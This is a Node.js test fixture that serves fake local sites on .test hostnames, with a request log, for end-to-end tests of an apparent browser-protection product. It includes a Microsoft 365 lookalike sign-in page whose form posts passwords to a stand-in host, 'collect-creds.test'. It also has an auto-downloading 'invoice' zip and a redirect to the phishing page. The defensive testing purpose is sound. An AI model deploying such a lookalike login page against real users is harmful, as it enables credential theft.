// Fake sites for the end-to-end tests: phishing and harmless pages under *.test hostnames (virtual hosts
// on one port), and a log of every request, so a test can prove which browser contacted which site, and when.
//   sites: http://<name>.test:8080/      log: http://127.0.0.1:8081/log
// Pages carry their query string into their links and redirects, so every test uses its own fresh
// addresses (a marker in the query) and finds its own requests in the shared log.
// The employee browser maps *.test to 127.0.0.1; the sandbox container reaches this machine through
// Docker's host-gateway, which Docker Desktop forwards to 127.0.0.1 here.
import http from "node:http";

const SITE_PORT = 8080;
const LOG_PORT = 8081;
const log = [];

const site = (host, path = "/") => `http://${host}:${SITE_PORT}${path}`;
const esc = (text) => String(text).replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);

const page = (title, body, head = "") => `<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>${title}</title>${head}
<style>body{margin:0;font-family:"Segoe UI",Arial,sans-serif;background:#f2f2f2;color:#1b1b1b}
.box{max-width:440px;margin:80px auto;background:#fff;padding:44px;box-shadow:0 2px 6px rgba(0,0,0,.2)}
input{display:block;width:100%;box-sizing:border-box;margin:12px 0;padding:8px;border:0;border-bottom:1px solid #666;font-size:15px}
button{background:#0067b8;color:#fff;border:0;padding:8px 32px;font-size:15px;float:right}
.ms{display:flex;gap:2px;flex-wrap:wrap;width:22px;margin-right:8px}.ms i{width:10px;height:10px;display:block}
.logo{display:flex;align-items:center;font-size:20px;color:#5e5e5e;margin-bottom:16px}</style></head><body>${body}</body></html>`;

// A Microsoft 365 sign-in that sends the password to another site.
const microsoftLogin = () =>
  page(
    "Sign in to your account",
    `<div class="box"><div class="logo"><span class="ms"><i style="background:#f25022"></i><i style="background:#7fba00"></i>
<i style="background:#00a4ef"></i><i style="background:#ffb900"></i></span>Microsoft</div>
<h2>Sign in</h2><p>Your Microsoft 365 session has expired. Sign in again to keep access to your mailbox.</p>
<form method="post" action="http://collect-creds.test:${SITE_PORT}/submit"><input type="email" name="login" placeholder="Email, phone, or Skype">
<input type="password" name="passwd" placeholder="Password"><button>Sign in</button></form></div>`,
  );

const recipe = () =>
  page(
    "Weeknight Lentil Soup · Harmless Recipes",
    `<div class="box"><h2>Weeknight Lentil Soup</h2><p>A cozy soup with red lentils, carrots, cumin and lemon. Ready in 30 minutes.</p>
<ul><li>1 cup red lentils</li><li>2 carrots, diced</li><li>1 tsp cumin</li><li>Juice of half a lemon</li></ul>
<p>Simmer everything in 5 cups of broth for 20 minutes, then blend half for a creamy texture.</p></div>`,
  );

// Starts downloading a zip file as soon as it opens.
const invoice = () =>
  page(
    "Your invoice is ready",
    `<div class="box"><h2>Invoice #88213</h2><p>Your download will start automatically.</p></div>
<script>setTimeout(()=>{location.href='/invoice.zip'},300)</script>`,
  );

const staffNotice = () =>
  page("Staff noticeboard", `<div class="box"><h2>Staff noticeboard</h2><p>The kitchen on floor 2 is closed for cleaning on Friday.</p></div>`);

// The company intranet (acme-corp.test is a company domain, so it loads without a check).
const intranet = ({ query }) =>
  page(
    "Acme intranet",
    `<div class="box"><h2>Acme intranet</h2><p><a id="phish" href="${esc(site("m365-login.secure-docs.test", `/${query}`))}">Shared document</a></p>
<p><a id="safe" href="${esc(site("harmless-recipes.test", `/${query}`))}">Recipe of the week</a></p>
<p><a id="redirect" href="${esc(site("go.acme-corp.test", `/${query}`))}">Short link</a></p></div>`,
  );

// Speculation rules that prefetch an allowed company page (the control: it shows this browser really
// preloads) and an unchecked site, which the page also links to. The test browser treats these origins
// as secure, since Chrome only preloads from and to secure ones.
const speculation = ({ query }) => {
  const target = site("spring-sale.test", `/${query}`);
  const rules = { prefetch: [{ source: "list", urls: [site("events.acme-corp.test", `/${query}`), target] }] };
  return page(
    "Acme news",
    `<div class="box"><h2>Acme news</h2><p>The new office opens next month.</p><p><a id="sale" href="${esc(target)}">Staff discounts</a></p></div>
<script type="speculationrules">${JSON.stringify(rules).replace(/</g, "\\u003c")}</script>`,
  );
};

const sites = {
  "m365-login.secure-docs.test": microsoftLogin,
  "harmless-recipes.test": recipe,
  "auto-download.test": invoice,
  // The sandbox resolves this one to a private address, which its proxy refuses: it comes back suspicious.
  "private-net.test": staffNotice,
  "spring-sale.test": () => page("Spring sale", `<div class="box"><h2>Spring sale</h2><p>20% off garden furniture this week.</p></div>`),
  "home.acme-corp.test": intranet,
  "go.acme-corp.test": ({ query }) => ({ redirect: site("m365-login.secure-docs.test", `/${query}`) }),
  "news.acme-corp.test": speculation,
  "events.acme-corp.test": () => page("Acme events", `<div class="box"><h2>Events calendar</h2></div>`),
};

http
  .createServer((req, res) => {
    const host = (req.headers.host || "").split(":")[0].toLowerCase();
    log.push({ at: Date.now(), host, path: req.url, method: req.method, ua: req.headers["user-agent"] || "", purpose: req.headers["sec-purpose"] || "" });
    const url = new URL(req.url, "http://localhost");
    if (url.pathname === "/invoice.zip") {
      res.writeHead(200, { "Content-Type": "application/zip", "Content-Disposition": 'attachment; filename="invoice.zip"' });
      return res.end(Buffer.from("PK\x05\x06" + "\x00".repeat(18), "binary"));
    }
    const handler = url.pathname === "/favicon.ico" ? null : sites[host];
    if (!handler) {
      res.writeHead(404, { "Content-Type": "text/plain" });
      return res.end("not found");
    }
    const out = handler({ query: url.search });
    if (out.redirect) {
      res.writeHead(302, { Location: out.redirect });
      return res.end();
    }
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
    res.end(out);
  })
  .listen(SITE_PORT, "127.0.0.1");

http
  .createServer((_req, res) => {
    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(JSON.stringify(log));
  })
  .listen(LOG_PORT, "127.0.0.1", () => console.log(`fake sites on :${SITE_PORT}, request log on :${LOG_PORT}`));
